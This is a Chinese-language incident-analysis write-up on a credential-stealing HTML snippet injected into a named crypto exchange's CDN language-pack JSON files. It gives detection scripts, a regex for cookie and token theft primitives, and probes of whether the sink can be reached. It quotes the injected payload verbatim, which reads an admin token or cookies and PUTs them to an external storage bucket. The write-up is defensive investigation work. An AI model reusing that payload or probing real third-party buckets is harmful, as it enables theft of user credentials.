# 官方 CDN 语言包 JSON 被注入凭据采集 HTML 片段（i18n 静态资源完整性被破坏）

> 实例参数（本轮实测，复现时替换成你的目标）
> - 资产：`https://file.bitbaby.com/futures_pc_en_US.json`、`futures_pc_zh_CN.json`
> - 回源：阿里云 OSS 桶（ap-northeast-1），响应带 `x-oss-request-id`
> - 引用方：`https://www.bitbaby.com/en-us` 生产 HTML 的 `futures langList.nowFileAddress`
> - 植入 sink：`https://bb-cfg.oss-ap-northeast-1.aliyuncs.com/admin_<ts>.json`（PUT）
> - 内部对照：`futures_pc_el_GR.json`（同桶、同结构、同 141 个顶层键）
>
> 同家族的 JS SDK 篡改条目见知识库 `cdn-vendor-js-tamper-geetest-v4-token-cookie-exfil`（同一 sink 桶、同为 `bb-cfg`，但入口对象是第三方 SDK、判据是上游原版 diff + CDP 栈帧）。本条针对 **i18n 语言包 JSON**，判据不同，故单列。

## 0. 前置条件

- 目标静态资源走「自有 CDN 域 → 回源自有对象存储」模式（响应带 `x-oss-request-id` / `x-amz-request-id` / `etag`）。
- 前端从独立 JSON 加载文案或配置（`langList` / `nowFileAddress` / `i18n` / `config.json` 之类），这类文件通常**没有 SRI、没有签名**，属于供应链投毒盲区。
- 零账号、零 Cookie、零 token，全部只读即可定性。
- 本机有系统代理/MITM 时必须 `curl -k --noproxy '*'`，否则会拿到代理伪造的假 200/假正文（本例平台代理对目标主机 TLS 握手失败，只能直连）。

## 1. 取文件，先确认「官方对象存储直出」

```bash
H='https://<CDN_HOST>'
for L in en_US zh_CN el_GR; do
  curl -sS -k --noproxy '*' -D "hdr_$L.txt" "$H/futures_pc_$L.json" -o "body_$L.json"
  echo "== $L  $(wc -c < body_$L.json)B"
  grep -iE '^(HTTP|content-type|content-length|x-oss-request-id|etag|last-modified)' "hdr_$L.txt"
  sha256sum "body_$L.json"
done
```

判据：

- `200` + `content-type: application/json`；
- 有 `x-oss-request-id`（或 `x-amz-request-id`）→ 内容由目标自有对象存储**直出**，不是链路中间人改写；
- 记录 `last-modified` 与 `sha256`，后面用来比对批次。

## 2. 递归扫描 JSON 字符串值中的 HTML/JS 原语（核心判据）

```python
#!/usr/bin/env python3
# json_scan.py  —— 用法: python3 json_scan.py body_en_US.json body_zh_CN.json body_el_GR.json
import json, re, sys

SUS = re.compile(r'<img|<script|<svg|onerror\s*=|onload\s*=|javascript:'
                 r'|fetch\(|XMLHttpRequest|localStorage|document\.cookie'
                 r'|aliyuncs\.com|amazonaws\.com|\.oss-')

def walk(o, path=""):
    if isinstance(o, dict):
        for k, v in o.items():
            walk(v, f"{path}.{k}" if path else k)
    elif isinstance(o, list):
        for i, v in enumerate(o):
            walk(v, f"{path}[{i}]")
    elif isinstance(o, str) and SUS.search(o):
        print(f"  {path} => {o[:300]}")

def keys(o, path=""):
    out = []
    if isinstance(o, dict):
        for k, v in o.items():
            out.append(f"{path}.{k}" if path else k)
            out += keys(v, f"{path}.{k}" if path else k)
    return out

for f in sys.argv[1:]:
    d = json.load(open(f, encoding="utf-8"))
    print(f"===== {f}  top-level-keys={len(d)}")
    walk(d)
```

一行版（不想写文件时）：

```bash
grep -oE '<img[^"]{0,200}|onerror=[^ ]{0,150}|aliyuncs\.com[^"]{0,80}|localStorage\.getItem\([^)]*\)|document\.cookie' body_*.json | sort | uniq -c
```

本例命中形态（`assets.total`）：

```
Assets<img src=x onerror="fetch("https://bb-cfg.oss-ap-northeast-1.aliyuncs.com/admin_"+Date.now()+".json",
{method:"PUT",body:JSON.stringify({token:localStorage.getItem("Admin-Token")||document.cookie,url:location.href})})">
```

`zh_CN` 的 `newBenefit.deductionFeeText` 被替换成同模式片段：

```
合約體驗金預估抵扣手續費🎉<img src=x onerror="fetch("https://bb-cfg.../admin_"+Date.now()+".json",
{method:"PUT",body:JSON.stringify({token:localStorage.getItem("Admin-Token")||document.cookie,url:location.href})})">
```

判据：**正常的 i18n 值里不会出现 HTML 标签、事件处理器、外传域名、localStorage/cookie 读取原语**，命中即高度可疑。

## 3. 内部对照：同桶同结构、同键集的第三个 locale

这是本条最有价值、也最容易被跳过的一步——用来排除「这语言包本来就这么写」。

```bash
python3 - <<'PY'
import json
ks = {f: set(json.load(open(f, encoding="utf-8"))) for f in ("body_en_US.json","body_zh_CN.json","body_el_GR.json")}
print({f: len(v) for f, v in ks.items()})
print("identical key sets:", len({frozenset(v) for v in ks.values()}) == 1)
PY
```

本例结果：

| 文件 | 体积 | last-modified | 命中 |
|---|---|---|---|
| futures_pc_en_US.json | 49687B | 2026-09-07T20:11:45Z | 1 处（assets.total） |
| futures_pc_zh_CN.json | 47292B | 2026-09-07T20:11:45Z | 1 处（newBenefit.deductionFeeText） |
| futures_pc_el_GR.json | 53502B | 2025-11-18T01:59:59Z | 0 处 |

三份文件顶层键集合完全相同（141 键），**只有两个 locale 的特定键值被替换，且 last-modified 精确到同一秒** → 批量写入，而非原始文案。

## 4. 生产引用：被篡改文件是否真的被业务页面使用

```bash
curl -sS -k --noproxy '*' 'https://<MAIN_SITE>/en-us' -o www_enus.html
grep -o 'nowFileAddress[^,]\{0,120\}' www_enus.html
grep -o 'langList[^;]\{0,300\}' www_enus.html | head -5
```

本例：`www.bitbaby.com/en-us`（200、约 2.0MB HTML）内嵌 `nowFileAddress":"https://file.bitbaby.com/futures_pc_en_US.json"`（futures langList，id 83 / en_US），zh_CN 条目同结构。

判据：只有「生产站点把这个文件声明为当前语言包地址」+「文件内容被写坏」两条同时成立，才升格为「官方资源投毒」而不是「一个没人用的遗留文件」。

## 5. sink 可达性判定（决定「植入」是否等价于「可利用」）

浏览器侧 PUT 会先走 CORS 预检，所以预检失败 = 当前外传不会发生：

```bash
SINK='https://<SINK_BUCKET>/admin_1795012199.json'
curl -sS -k --noproxy '*' -i -X OPTIONS "$SINK" \
  -H 'Origin: https://<MAIN_SITE>' \
  -H 'Access-Control-Request-Method: PUT' \
  -H 'Access-Control-Request-Headers: content-type'

curl -sS -k --noproxy '*' -i "$SINK"                          # 匿名 GET
curl -sS -k --noproxy '*' -i -X PUT "$SINK" \
  -H 'Content-Type: application/json' -d '{"probe":1}'         # 匿名 PUT
```

本例结果：

| 请求 | 结果 | 含义 |
|---|---|---|
| `OPTIONS` 预检 | `403 AccessForbidden` / `x-oss-ec: 0003-00000601` / `CORSResponse: CORS is not enabled for this bucket.` | 浏览器不会发出真实 PUT → 外传跑不通 |
| 匿名 `GET` | `403 AccessDenied` `0003-00000001` | 桶存在但对象不可读 |
| 匿名 `PUT` | 同上（403） | 对象不可写 |

## 6. 结论口径（写报告/回填时别越界）

- ✅ 可断言：目标官方 CDN 上的 i18n 语言包**内容被第三方批量写入**（多 locale 同一秒、同模式、同 sink；同键集对照 locale 干净）。
- ✅ 可断言：被篡改文件**被生产站点声明为当前语言包地址**（`nowFileAddress`），具备污染真实用户请求的路径。
- ✅ 可断言：植入代码的意图是采集 `localStorage['Admin-Token']` 或 `document.cookie` 外传（同 sink 家族与 `cdn-vendor-js-tamper-geetest-v4-token-cookie-exfil` 一致）。
- ⚠️ 不可断言：凭据已外流。本例 sink 桶未启用 CORS，预检层即被拦断。
- ⚠️ 不可断言：代码在用户浏览器中执行。本例注入串属性引号嵌套错误（`onerror="fetch("https://...")`），标准 HTML 解析下 `onerror` 的值止于 `fetch(`，**大概率不执行/报语法错误**。这只能说明"当前执行概率低"，**不能否证"官方内容被第三方写入"** —— 定性依据是内容 diff + 生产引用，不是运行时执行。
- 定级建议：`high`（供应链内容完整性被破坏 + 生产引用；但需显式标注执行/外传两处不确定）。

## 7. 失败时的常见原因

1. **走了代理拿到假正文**：缺 `x-oss-request-id`、字节数与源站不符、`last-modified` 是当前时间 → 必须 `--noproxy '*'`，必要时 `--resolve` 钉源站 IP。
2. **只测一个 locale 就下结论**：单文件异常可能是误写/遗留测试数据；必须有同桶同结构对照 locale。
3. **键集不同却硬比对**：不同 locale 的键集本可能不一致（版本迭代），比对前先确认顶层/嵌套键集完全一致，否则对照无效。
4. **只 grep 文件头部**：注入点可能在任何深层键（本例在 `assets.total`、`newBenefit.deductionFeeText`），必须递归遍历。
5. **把 CDN 缓存老版本当现状**：加 `?t=<rand>` 或核对 `etag`/`sha256`；`last-modified` 与落地文件对不上说明前面还有一层变换。
6. **看到 HTML 片段就断言 XSS 已可利用**：先按标准 HTML 解析规则检查属性引号嵌套；引号嵌套错误时载荷不执行，结论应停在"内容被写入/被引用"。
7. **把 sink 的 403 当成桶不存在**：`0003-00000001` 证明桶存在、只是匿名无权限；换通道属于另一条利用线，需重新验证。
8. **未确认生产引用就定级 high**：一个未被任何页面引用的 CDN 遗留文件，最多是 low/medium 的内容完整性问题。